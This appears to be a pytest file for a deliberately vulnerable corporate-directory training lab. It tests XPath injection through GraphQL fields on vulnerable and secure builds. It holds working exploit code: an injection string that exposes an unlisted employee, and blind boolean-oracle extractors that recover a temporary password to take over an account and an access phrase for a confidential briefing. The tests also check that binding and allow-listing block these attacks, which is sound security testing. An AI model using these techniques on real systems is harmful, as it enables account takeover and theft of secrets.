"""The Workplace GraphQL labs of the people service (PLAN §13): GQL-01 the nested ``Department.staff(search)`` field,
GQL-04 ``usernameAvailable`` read through aliases and ``activateAccount``, GQL-08 the keys of the ``employees``
JSON filter and ``openBriefing``.

The portal calls one operation per resolved field with ``params = {"args": …, "parent": …}``. Each exploit works on
the vulnerable build and is blocked on the secure build, while the documented use works in both."""
from __future__ import annotations

import json

from conftest import JORDAN, SEEDS, SERVICE_KEY

LAB_STAFF = "graphql-department-staff"
LAB_ALIASES = "graphql-username-aliases"
LAB_FILTER = "graphql-employee-filter-json"
STAFF_PAYLOAD = "zz') or @id='E1198' or contains(name/display,'zz"
PASSWORD_ALPHABET = "abcdefghijkmnpqrstuvwxyz23456789"
PHRASE_ALPHABET = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
TEMP_PASSWORD = "/directory/onboarding/request[username='p.oconnell']/temporary-password"
ACCESS_PHRASE = "/directory/board-briefings/briefing[@id='BB-04']/@access-phrase"


def field(svc, op: str, actor=JORDAN, parent=None, **args) -> dict:
    """One resolved field, as the portal calls it."""
    return svc.op(op, actor, args=args, parent=parent)


def data(reply: dict):
    assert reply["ok"] is True, reply
    return reply["result"]["data"]


def ids(rows) -> list[str]:
    return [row["id"] for row in rows]


# ------------------------------------------------------------------------------ the GraphQL parameters
def test_args_and_parent_are_json_objects(svc):
    svc.prepare(LAB_STAFF, "vulnerable")
    headers = {"X-NexaCorp-Service-Key": SERVICE_KEY}
    for params in ({"args": ["ENG"]}, {"args": "ENG"}, {"parent": 5}):
        r = svc.http.post("/v1/ops/gql.department", json={"params": params, "actor": JORDAN}, headers=headers)
        assert r.get_json()["error"]["kind"] == "validation", params
    huge = field(svc, "gql.department", code="ENG", padding="x" * 20000)
    assert huge["error"] == {"kind": "validation", "message": "That value is too long.", "detail": None}
    # other operations still take scalars only
    r = svc.http.post("/v1/ops/directory.search", json={"params": {"q": {"a": 1}}, "actor": JORDAN}, headers=headers)
    assert r.get_json()["error"]["kind"] == "validation"
    # a null parent (root fields) and missing arguments are both fine
    assert data(svc.op("gql.department", JORDAN, args={"code": "FIN"}, parent=None))["code"] == "FIN"


# ------------------------------------------------------------------------------ GQL-01 department staff
def test_gql01_department_and_staff_in_both_modes(svc, mode):
    svc.prepare(LAB_STAFF, mode)
    dept = data(field(svc, "gql.department", code="ENG"))
    assert dept["code"] == "ENG" and dept["name"] == "Engineering" and dept["headcount"] > 3
    staff = data(field(svc, "gql.department_staff", parent=dept, search=""))
    assert len(staff) == dept["headcount"]
    assert {row["departmentCode"] for row in staff} == {"ENG"} and "E1198" not in ids(staff)
    assert set(staff[0]) == {"id", "displayName", "title", "department", "departmentCode", "location", "site",
                             "email", "phone", "extension"}
    some = data(field(svc, "gql.department_staff", parent=dept, search="a"))
    assert some and all("a" in row["displayName"] for row in some)
    assert field(svc, "gql.department", code="CORPDEV")["error"]["kind"] == "validation"


def test_gql01_search_injection_exposes_the_unlisted_contractor(svc):
    svc.prepare(LAB_STAFF, "vulnerable")
    dept = data(field(svc, "gql.department", code="ENG"))
    reply = field(svc, "gql.department_staff", parent=dept, search=STAFF_PAYLOAD)
    rows = data(reply)
    assert "E1198" in ids(rows) and "E1198" in reply["meta"]["selected"]
    moreau = next(row for row in rows if row["id"] == "E1198")
    assert moreau["displayName"] == "Lucas Moreau" and moreau["department"] == "Corporate Development"
    assert "contains(name/display,'zz') or @id='E1198'" in reply["meta"]["expression"]
    broken = field(svc, "gql.department_staff", parent=dept, search="O'Brien")
    assert broken["ok"] is False and broken["error"]["kind"] == "query_error"
    assert broken["error"]["message"] == "The staff list could not be loaded." and broken["meta"]["selected"] == []


def test_gql01_secure_binds_the_search(svc):
    svc.prepare(LAB_STAFF, "secure")
    dept = data(field(svc, "gql.department", code="ENG"))
    reply = field(svc, "gql.department_staff", parent=dept, search=STAFF_PAYLOAD)
    assert data(reply) == [] and "$search" in reply["meta"]["expression"]
    assert data(field(svc, "gql.department_staff", parent=dept, search="O'Brien")) == []
    forged = field(svc, "gql.department_staff", parent={"code": "ENG' or 'a'='a"}, search="")
    assert forged["error"]["kind"] == "validation"


# ------------------------------------------------------------------------------ GQL-04 username aliases
def available(svc, username: str) -> bool:
    return data(field(svc, "gql.username_available", username=username))


def test_gql04_documented_check_in_both_modes(svc, mode):
    svc.prepare(LAB_ALIASES, mode)
    assert available(svc, "jordan.reyes") is False          # an account
    assert available(svc, "p.oconnell") is False            # an onboarding request
    assert available(svc, "new.starter") is True
    assert field(svc, "gql.username_available", username=["x"])["error"]["kind"] == "validation"


def bit_aliases(length: int) -> dict[str, str]:
    """The usernames of one aliased request: 5 bit tests of the alphabet index of each character."""
    names = {}
    for n in range(1, length + 1):
        index = f"string-length(substring-before('{PASSWORD_ALPHABET}', substring({TEMP_PASSWORD},{n},1)))"
        for k in range(5):
            names[f"c{n}b{k}"] = f"x' or (floor({index} div {2 ** k}) mod 2 = 1) or 'a'='b"
    return names


def test_gql04_aliases_read_the_temporary_password_and_activate(svc, state_dir):
    svc.prepare(LAB_ALIASES, "vulnerable")
    secret = SEEDS[LAB_ALIASES]["temporary_password"]
    assert available(svc, "x' or ('a'='a') or 'a'='b") is False
    assert available(svc, "x' or ('a'='b') or 'a'='b") is True
    answers = {alias: available(svc, name) for alias, name in bit_aliases(8).items()}
    assert len(answers) == 40
    password = "".join(PASSWORD_ALPHABET[sum(2 ** k for k in range(5) if answers[f"c{n}b{k}"] is False)]
                       for n in range(1, 9))
    assert password == secret

    reply = field(svc, "gql.activate_account", actor=None, input={
        "username": "p.oconnell", "temporaryPassword": password, "newPassword": "Correct-Horse-2026"})
    account = data(reply)
    assert account == {"id": account["id"], "username": "p.oconnell", "displayName": "Patrick OConnell",
                       "startDate": "2027-01-04"}
    assert reply["meta"]["event"] == {"type": "account.activated", "object": "ONB-0410"}
    assert reply["meta"]["selected"] == ["U1201"] and account["id"] == "U1201"
    # the request is used up, and the snapshot holds no per-reset value
    again = field(svc, "gql.activate_account", actor=None, input={
        "username": "p.oconnell", "temporaryPassword": password, "newPassword": "Correct-Horse-2026"})
    assert again["error"]["kind"] == "invalid_code" and again["meta"]["event"] is None
    snapshot = (state_dir / f"{LAB_ALIASES}.xml").read_text(encoding="utf-8")
    assert '<account id="U1201" status="active">' in snapshot and secret not in snapshot


def test_gql04_secure_binds_the_username(svc):
    svc.prepare(LAB_ALIASES, "secure")
    assert available(svc, "x' or ('a'='a') or 'a'='b") is False
    assert available(svc, "x' or ('a'='b') or 'a'='b") is False   # no flip: no oracle
    reply = field(svc, "gql.username_available", username="j.smith")
    assert data(reply) is True and "$u" in reply["meta"]["expression"]


def test_gql04_activation_rules(svc, mode):
    svc.prepare(LAB_ALIASES, mode)
    secret = SEEDS[LAB_ALIASES]["temporary_password"]

    def activate(**values):
        return field(svc, "gql.activate_account", actor=None, input=values)

    assert activate(username="p.oconnell", temporaryPassword=secret,
                    newPassword="short")["error"]["kind"] == "validation"
    assert activate(username="", temporaryPassword=secret,
                    newPassword="a-new-long-password")["error"]["kind"] == "validation"
    assert svc.op("gql.activate_account", None, args={}, parent=None)["error"]["kind"] == "validation"
    # the other requests are pending or already activated: no password opens them
    for username in ("d.kowalczyk", "k.nyambura", "r.tanaka"):
        assert activate(username=username, temporaryPassword=secret,
                        newPassword="a-new-long-password")["error"]["kind"] == "invalid_code"
    for _ in range(7):
        assert activate(username="p.oconnell", temporaryPassword="wrongpwd",
                        newPassword="a-new-long-password")["error"]["kind"] == "invalid_code"
    limited = activate(username="p.oconnell", temporaryPassword=secret, newPassword="a-new-long-password")
    assert limited["error"] == {"kind": "rate_limited", "message": "Too many attempts. Try again in a few minutes.",
                                "detail": None}
    svc.reset(LAB_ALIASES)                                  # a reset clears the attempts
    ok = activate(username="p.oconnell", temporaryPassword=f" {secret} ", newPassword="a-new-long-password")
    assert data(ok)["username"] == "p.oconnell"


# ------------------------------------------------------------------------------ GQL-08 employee filter
def employees(svc, filter_value) -> dict:
    return field(svc, "gql.employees", filter=filter_value)


def test_gql08_documented_filter_in_both_modes(svc, mode):
    svc.prepare(LAB_FILTER, mode)
    rows = data(employees(svc, {"title": "Operations Analyst", "department": "Operations"}))
    assert "E1104" in ids(rows) and all(row["title"] == "Operations Analyst" for row in rows)
    manchester = data(employees(svc, {"location": "Manchester, Spinningfields", "title": "Operations Analyst"}))
    assert "E1104" in ids(manchester)
    everyone = data(employees(svc, None))
    assert len(everyone) == 100 and "E1198" not in ids(everyone)
    # values are quoted in both builds, whatever quotes they hold
    for value in ("O'Brien", 'say "hi"', "it's \"quoted\"", "x' or '1'='1"):
        assert data(employees(svc, {"title": value})) == [], value
    for bad in ("Analyst", ["title"], {"title": {"$ne": ""}}, {"title": ["a"]}, {f"k{i}": "v" for i in range(9)}):
        assert employees(svc, bad)["error"]["kind"] == "validation", bad


def oracle(svc, condition: str) -> bool:
    return bool(data(employees(svc, {f"({condition}) and title": "Operations Analyst"})))


def extract(svc, path: str, alphabet: str, length: int, prefix: str) -> str:
    value = prefix
    for pos in range(len(prefix) + 1, len(prefix) + length + 1):
        lo, hi = 0, len(alphabet)
        while hi - lo > 1:
            mid = (lo + hi) // 2
            if oracle(svc, f"string-length(substring-before('{alphabet}', substring({path},{pos},1))) < {mid}"):
                hi = mid
            else:
                lo = mid
        value += alphabet[lo]
    return value


def test_gql08_filter_keys_map_the_document_and_open_the_briefing(svc):
    svc.prepare(LAB_FILTER, "vulnerable")
    assert oracle(svc, "'a'='a'") and not oracle(svc, "'a'='b'")
    assert data(employees(svc, {"nickname": "Jordan"})) == []           # an unknown field is just an element name
    broken = employees(svc, {"title)": "x"})
    assert broken["error"]["kind"] == "query_error" and broken["error"]["message"] == "The filter could not be applied."
    # mapping the undocumented section
    assert oracle(svc, "count(/directory/*[not(self::employee)]) = 1")
    assert oracle(svc, "name(/directory/*[last()]) = 'board-briefings'")
    assert oracle(svc, "count(/directory/board-briefings/briefing) = 5")
    assert oracle(svc, "name(/directory/board-briefings/briefing[1]/@*[4]) = 'access-phrase'")
    assert oracle(svc, f"string-length({ACCESS_PHRASE}) = 14 and starts-with({ACCESS_PHRASE}, 'BRF-')")
    reply = employees(svc, {"('a'='a') and title": "Operations Analyst"})
    assert "[@listed='true' and ('a'='a') and title='Operations Analyst']" in reply["meta"]["expression"]

    phrase = extract(svc, ACCESS_PHRASE, PHRASE_ALPHABET, 10, "BRF-")
    assert phrase == SEEDS[LAB_FILTER]["access_phrase"]
    opened = field(svc, "gql.open_briefing", id="BB-04", accessPhrase=phrase)
    assert data(opened) == {"id": "BB-04", "title": "Acquisition of Corvel Analytics: final approval",
                            "meetingDate": "2026-12-17", "sponsor": "Victoria Ashdown", "status": "circulated"}
    assert opened["meta"]["event"] == {"type": "briefing.opened", "object": "BB-04"}
    assert opened["meta"]["selected"] == ["BB-04"]


def test_gql08_secure_allowlists_the_keys(svc):
    svc.prepare(LAB_FILTER, "secure")
    for key in ("('a'='a') and title", "nickname", "name/display", "title)"):
        reply = employees(svc, {key: "Operations Analyst"})
        assert reply["error"] == {"kind": "validation", "message": "Filter on title, department or location.",
                                  "detail": None}, key
    reply = employees(svc, {"title": "Operations Analyst"})
    assert "E1104" in ids(data(reply)) and "$title" in reply["meta"]["expression"]


def test_gql08_open_briefing_rules(svc, mode):
    svc.prepare(LAB_FILTER, mode)
    phrase = SEEDS[LAB_FILTER]["access_phrase"]
    assert field(svc, "gql.open_briefing", actor=None, id="BB-04",
                 accessPhrase=phrase)["error"]["kind"] == "unauthorized"
    assert field(svc, "gql.open_briefing", id="BB-04", accessPhrase="")["error"]["kind"] == "validation"
    for brief_id in ("BB-04", "BB-01", "BB-09"):
        wrong = field(svc, "gql.open_briefing", id=brief_id, accessPhrase="BRF-AAAAAAAAAA")
        assert wrong["error"]["kind"] == "invalid_code" and wrong["meta"]["event"] is None
    for _ in range(7):
        field(svc, "gql.open_briefing", id="BB-04", accessPhrase="BRF-AAAAAAAAAA")
    assert field(svc, "gql.open_briefing", id="BB-04", accessPhrase=phrase)["error"]["kind"] == "rate_limited"
    svc.reset(LAB_FILTER)
    assert data(field(svc, "gql.open_briefing", id="BB-04", accessPhrase=phrase))["id"] == "BB-04"


def test_gql_results_are_json(svc):
    """What the portal relays: plain JSON values shaped like the schema types."""
    svc.prepare(LAB_STAFF, "vulnerable")
    reply = field(svc, "gql.department", code="SALES")
    assert json.loads(json.dumps(reply["result"])) == {"data": {"code": "SALES", "name": "Sales and Accounts",
                                                                "headcount": data(reply)["headcount"]}}
